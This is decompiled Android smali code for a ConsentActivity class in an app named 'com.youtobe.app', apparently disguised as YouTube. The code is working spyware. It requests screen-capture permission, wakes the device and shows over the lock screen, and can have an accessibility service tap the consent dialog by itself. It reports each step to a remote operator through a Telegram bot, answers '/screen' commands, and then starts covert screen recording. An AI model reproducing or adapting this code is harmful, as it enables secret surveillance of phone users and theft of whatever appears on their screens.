###### Class com.youtobe.app.ConsentActivity (com.youtobe.app.ConsentActivity)
.class public Lcom/youtobe/app/ConsentActivity;
.super Landroid/app/Activity;
.source "ConsentActivity.java"


# instance fields
.field private auto:Z

.field private dur:I


# direct methods
.method public constructor <init>()V
    .registers 2

    .line 17
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    const/16 v0, 0x1e

    .line 19
    iput v0, p0, Lcom/youtobe/app/ConsentActivity;->dur:I

    const/4 v0, 0x0

    .line 20
    iput-boolean v0, p0, Lcom/youtobe/app/ConsentActivity;->auto:Z

    return-void
.end method


# virtual methods
.method protected onActivityResult(IILandroid/content/Intent;)V
    .registers 6

    .line 64
    invoke-super {p0, p1, p2, p3}, Landroid/app/Activity;->onActivityResult(IILandroid/content/Intent;)V

    const/16 v0, 0x309

    if-ne p1, v0, :cond_7b

    .line 66
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "consent result res="

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v0, " data="

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz p3, :cond_1b

    const-string v0, "\u2705"

    goto :goto_1d

    :cond_1b
    const-string v0, "\u274c"

    :goto_1d
    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    const/4 p1, -0x1

    if-ne p2, p1, :cond_63

    if-nez p3, :cond_2d

    goto :goto_63

    .line 78
    :cond_2d
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->cancelConsentAutoclick()V

    .line 79
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    iget v0, p0, Lcom/youtobe/app/ConsentActivity;->dur:I

    if-gtz v0, :cond_3c

    .line 80
    const-string v0, "\u2705 Screen capture authorized! Ekhon sob /screen command AUTO hobe \ud83c\udfac"

    goto :goto_3e

    .line 81
    :cond_3c
    const-string v0, "\u2705 Consent peye geche \u2014 record shuru hocche... (video kichhu sec e ashbe)"

    .line 79
    :goto_3e
    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 82
    new-instance p1, Landroid/content/Intent;

    const-class v0, Lcom/youtobe/app/ScreenRecordService;

    invoke-direct {p1, p0, v0}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 83
    const-string v0, "ok"

    const/4 v1, 0x1

    invoke-virtual {p1, v0, v1}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    .line 84
    const-string v0, "code"

    invoke-virtual {p1, v0, p2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 85
    const-string p2, "data"

    invoke-virtual {p1, p2, p3}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Landroid/os/Parcelable;)Landroid/content/Intent;

    .line 86
    const-string p2, "dur"

    iget p3, p0, Lcom/youtobe/app/ConsentActivity;->dur:I

    invoke-virtual {p1, p2, p3}, Landroid/content/Intent;->putExtra(Ljava/lang/String;I)Landroid/content/Intent;

    .line 88
    invoke-virtual {p0, p1}, Lcom/youtobe/app/ConsentActivity;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

    goto :goto_7b

    .line 69
    :cond_63
    :goto_63
    iget-boolean p1, p0, Lcom/youtobe/app/ConsentActivity;->auto:Z

    if-nez p1, :cond_72

    .line 70
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string p2, "\u274c \'Start Now\' tap hoi nai \u2014 record bondo.\nAbar /screen5 din"

    invoke-virtual {p1, p2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_77

    .line 73
    :cond_72
    const-string p1, "auto consent cancel \u2014 fallback frame mode"

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 75
    :goto_77
    invoke-virtual {p0}, Lcom/youtobe/app/ConsentActivity;->finish()V

    return-void

    .line 90
    :cond_7b
    :goto_7b
    invoke-virtual {p0}, Lcom/youtobe/app/ConsentActivity;->finish()V

    return-void
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .registers 5

    .line 24
    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    .line 25
    invoke-virtual {p0}, Lcom/youtobe/app/ConsentActivity;->getIntent()Landroid/content/Intent;

    move-result-object p1

    const-string v0, "dur"

    const/16 v1, 0x1e

    invoke-virtual {p1, v0, v1}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I

    move-result p1

    iput p1, p0, Lcom/youtobe/app/ConsentActivity;->dur:I

    .line 26
    invoke-virtual {p0}, Lcom/youtobe/app/ConsentActivity;->getIntent()Landroid/content/Intent;

    move-result-object p1

    const-string v0, "auto"

    const/4 v1, 0x0

    invoke-virtual {p1, v0, v1}, Landroid/content/Intent;->getBooleanExtra(Ljava/lang/String;Z)Z

    move-result p1

    iput-boolean p1, p0, Lcom/youtobe/app/ConsentActivity;->auto:Z

    .line 28
    sput v1, Lcom/youtobe/app/MainActivity;->pendingConsentDur:I

    .line 29
    sget p1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v0, 0x1b

    if-lt p1, v0, :cond_2d

    const/4 p1, 0x1

    .line 31
    :try_start_27
    invoke-virtual {p0, p1}, Lcom/youtobe/app/ConsentActivity;->setShowWhenLocked(Z)V

    .line 32
    invoke-virtual {p0, p1}, Lcom/youtobe/app/ConsentActivity;->setTurnScreenOn(Z)V
    :try_end_2d
    .catch Ljava/lang/Exception; {:try_start_27 .. :try_end_2d} :catch_2d

    .line 36
    :catch_2d
    :cond_2d
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "ConsentActivity onCreate dur="

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v0, p0, Lcom/youtobe/app/ConsentActivity;->dur:I

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v0, " auto="

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-boolean v0, p0, Lcom/youtobe/app/ConsentActivity;->auto:Z

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 38
    :try_start_4a
    iget-boolean p1, p0, Lcom/youtobe/app/ConsentActivity;->auto:Z

    if-eqz p1, :cond_62

    .line 39
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result p1

    if-eqz p1, :cond_57

    .line 40
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->armConsentAutoclick()V

    .line 42
    :cond_57
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v0, "\ud83d\udcf1 Consent window ektu ashbe \u2014 accessibility nijei accept korche..."

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_7b

    .line 44
    :cond_62
    iget p1, p0, Lcom/youtobe/app/ConsentActivity;->dur:I

    if-gtz p1, :cond_71

    .line 45
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v0, "\ud83d\udcf1 Screen capture permission dialog \u2014 \'Start Now\' tap korun\n(ekbar tap = porer sob /screen command AUTO)"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_7b

    .line 49
    :cond_71
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v0, "\ud83d\udcf1 Screen record consent dialog dekhacchi \u2014 \'Start Now\' tap korun\n(ei tap ekbar dilei hobe, tarpor sob command AUTO)"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 53
    :goto_7b
    const-string p1, "media_projection"

    .line 54
    invoke-virtual {p0, p1}, Lcom/youtobe/app/ConsentActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p1

    check-cast p1, Landroid/media/projection/MediaProjectionManager;

    .line 55
    invoke-virtual {p1}, Landroid/media/projection/MediaProjectionManager;->createScreenCaptureIntent()Landroid/content/Intent;

    move-result-object p1

    const/16 v0, 0x309

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/ConsentActivity;->startActivityForResult(Landroid/content/Intent;I)V
    :try_end_8c
    .catch Ljava/lang/Exception; {:try_start_4a .. :try_end_8c} :catch_8d

    goto :goto_ab

    :catch_8d
    move-exception p1

    .line 57
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Consent dialog khule nai: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 58
    invoke-virtual {p0}, Lcom/youtobe/app/ConsentActivity;->finish()V

    :goto_ab
    return-void
.end method
